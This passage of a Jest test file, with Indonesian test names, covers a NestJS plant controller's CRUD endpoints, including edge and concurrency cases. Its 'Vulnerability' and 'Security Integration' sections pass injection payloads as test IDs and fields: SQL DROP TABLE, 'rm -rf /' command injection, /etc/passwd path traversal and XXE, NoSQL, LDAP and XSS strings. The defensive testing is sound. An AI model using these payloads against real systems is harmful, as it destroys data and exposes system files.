        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani ID dengan whitespace', async () => {
        // Arrange
        const id = '  PLANT 001  ';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani ID yang sangat panjang', async () => {
        // Arrange
        const id = 'PLANT_' + 'A'.repeat(10000);
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani ID dengan karakter Unicode', async () => {
        // Arrange
        const id = 'PLANT_植物_001_🏭';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });
    });

    describe('🛡️ Vulnerability Test Cases', () => {
      it('harus menangani SQL injection attempt dalam ID', async () => {
        // Arrange
        const id = "'; DROP TABLE plants; --";
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani command injection attempt dalam ID', async () => {
        // Arrange
        const id = 'PLANT001; rm -rf /';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani path traversal attempt dalam ID', async () => {
        // Arrange
        const id = '../../../etc/passwd';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani NoSQL injection attempt dalam ID', async () => {
        // Arrange
        const id = '{"$ne": null}';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani LDAP injection attempt dalam ID', async () => {
        // Arrange
        const id = 'admin)(|(password=*))';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani XML/XXE injection attempt dalam ID', async () => {
        // Arrange
        const id =
          '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani buffer overflow attempt dengan ID sangat panjang', async () => {
        // Arrange
        const id = 'A'.repeat(1000000); // 1MB string
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus menangani Unicode exploitation dengan control characters', async () => {
        // Arrange
        const id = '\u0000\u001F\u007F\uFEFF\u200B\u200C\u200D';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });
    });
  });

  describe('integration scenarios', () => {
    describe('📊 Positive Integration Cases', () => {
      it('harus berhasil menjalankan operasi CRUD lengkap', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const entity = PlantTestDataFactory.createPlantEntity(dto);
        const pagingResponse = PlantTestDataFactory.createPagingResponse();

        mockService.create.mockResolvedValue(entity);
        mockService.paging.mockResolvedValue(pagingResponse);
        mockService.update.mockResolvedValue(entity);
        mockService.delete.mockResolvedValue(undefined);

        // Act & Assert
        // Create
        const created = await controller.create(dto);
        expect(created).toEqual(entity);

        // Read (Paging)
        const paged = await controller.getAll(
          PlantTestDataFactory.createPagingRequest(),
        );
        expect(paged).toEqual(pagingResponse);

        // Update
        const updated = await controller.update(dto.plantId, dto);
        expect(updated).toEqual(entity);

        // Delete
        const deleted = await controller.delete(dto.plantId);
        expect(deleted).toBeUndefined();

        // Verify all service calls
        expect(mockService.create).toHaveBeenCalledTimes(1);
        expect(mockService.paging).toHaveBeenCalledTimes(1);
        expect(mockService.update).toHaveBeenCalledTimes(1);
        expect(mockService.delete).toHaveBeenCalledTimes(1);
      });

      it('harus berhasil menangani multiple concurrent requests', async () => {
        // Arrange
        const requests = Array.from({ length: 5 }, (_, i) => ({
          plantId: `PLANT${String(i + 1).padStart(3, '0')}`,
          companyId: `COMPANY${String(i + 1).padStart(3, '0')}`,
          plantNm: `Plant ${i + 1}`,
          createdBy: 'admin',
          changedBy: 'admin',
        }));

        mockService.create.mockImplementation((entity) =>
          Promise.resolve(entity),
        );

        // Act
        const results = await Promise.all(
          requests.map((req) => controller.create(req)),
        );

        // Assert
        expect(results).toHaveLength(5);
        expect(mockService.create).toHaveBeenCalledTimes(5);
        results.forEach((result, index) => {
          expect(result.plantId).toBe(requests[index].plantId);
        });
      });
    });

    describe('❌ Negative Integration Cases', () => {
      it('harus menangani cascade failures', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const systemError = new Error('System-wide failure');

        mockService.create.mockRejectedValue(systemError);
        mockService.update.mockRejectedValue(systemError);
        mockService.delete.mockRejectedValue(systemError);

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.update(dto.plantId, dto)).rejects.toThrow(
          'System-wide failure',
        );
        await expect(controller.delete(dto.plantId)).rejects.toThrow(
          'System-wide failure',
        );
      });

      it('harus menangani partial failure dalam batch operations', async () => {
        // Arrange
        const requests = [
          {
            plantId: 'PLANT1',
            companyId: 'COMPANY001',
            plantNm: 'Plant 1',
            createdBy: 'admin',
            changedBy: 'admin',
          },
          {
            plantId: 'PLANT2',
            companyId: 'COMPANY002',
            plantNm: 'Plant 2',
            createdBy: 'admin',
            changedBy: 'admin',
          },
          {
            plantId: 'PLANT3',
            companyId: 'COMPANY003',
            plantNm: 'Plant 3',
            createdBy: 'admin',
            changedBy: 'admin',
          },
        ];

        mockService.create
          .mockResolvedValueOnce(
            PlantTestDataFactory.createPlantEntity(requests[0]),
          )
          .mockRejectedValueOnce(new Error('Failed to create PLANT2'))
          .mockResolvedValueOnce(
            PlantTestDataFactory.createPlantEntity(requests[2]),
          );

        // Act
        const results = await Promise.allSettled(
          requests.map((req) => controller.create(req)),
        );

        // Assert
        expect(results[0].status).toBe('fulfilled');
        expect(results[1].status).toBe('rejected');
        expect(results[2].status).toBe('fulfilled');
      });
    });

    describe('🔄 Edge Integration Cases', () => {
      it('harus menangani rapid successive operations pada entity yang sama', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const entity = PlantTestDataFactory.createPlantEntity(dto);

        mockService.create.mockResolvedValue(entity);
        mockService.update.mockResolvedValue(entity);
        mockService.delete.mockResolvedValue(undefined);

        // Act
        await controller.create(dto);
        await controller.update(dto.plantId, dto);
        await controller.delete(dto.plantId);

        // Assert
        expect(mockService.create).toHaveBeenCalledTimes(1);
        expect(mockService.update).toHaveBeenCalledTimes(1);
        expect(mockService.delete).toHaveBeenCalledTimes(1);
      });

      it('harus menangani stress test dengan banyak operasi simultan', async () => {
        // Arrange
        const operationCount = 100;
        const operations = Array.from({ length: operationCount }, (_, i) => {
          const dto = {
            plantId: `STRESS_PLANT${i}`,
            companyId: `STRESS_COMPANY${i}`,
            plantNm: `Stress Plant ${i}`,
            createdBy: 'admin',
            changedBy: 'admin',
          };
          return controller.create(dto);
        });

        mockService.create.mockImplementation((entity) =>
          Promise.resolve(entity),
        );

        // Act
        const results = await Promise.all(operations);

        // Assert
        expect(results).toHaveLength(operationCount);
        expect(mockService.create).toHaveBeenCalledTimes(operationCount);
      });
    });

    describe('🛡️ Security Integration Cases', () => {
      it('harus menangani coordinated security attacks', async () => {
        // Arrange
        const attackPayloads = [
          "'; DROP TABLE plants; --",
          '<script>alert("XSS")</script>',
          '$(rm -rf /)',
          '{"$ne": null}',
          'admin)(|(password=*))',
        ];

        mockService.create.mockImplementation((entity) =>
          Promise.resolve(entity),
        );

        // Act
        const results = await Promise.all(
          attackPayloads.map((payload, i) => {
            const dto = {
              plantId: `ATTACK${i}`,
              companyId: 'COMPANY001',
              plantNm: payload,
              createdBy: payload,
              changedBy: 'admin',
            };
            return controller.create(dto);
          }),
        );

        // Assert
        expect(results).toHaveLength(attackPayloads.length);
        expect(mockService.create).toHaveBeenCalledTimes(attackPayloads.length);
      });

      it('harus menangani mixed legitimate dan malicious requests', async () => {
        // Arrange
        const legitimateDto = PlantTestDataFactory.createValidPlantRequestDto();
        const maliciousDto = {
          plantId: 'HACK001',
          companyId: 'COMPANY001',
          plantNm: '<script>alert("hack")</script>',
          createdBy: 'admin; rm -rf /',
          changedBy: 'admin',
        };

        mockService.create.mockImplementation((entity) =>
          Promise.resolve(entity),
        );

        // Act
        const results = await Promise.all([
          controller.create(legitimateDto),
          controller.create(maliciousDto),
        ]);

        // Assert
        expect(results).toHaveLength(2);
        expect(results[0].plantId).toBe(legitimateDto.plantId);
        expect(results[1].plantId).toBe(maliciousDto.plantId);
      });
    });
  });
});
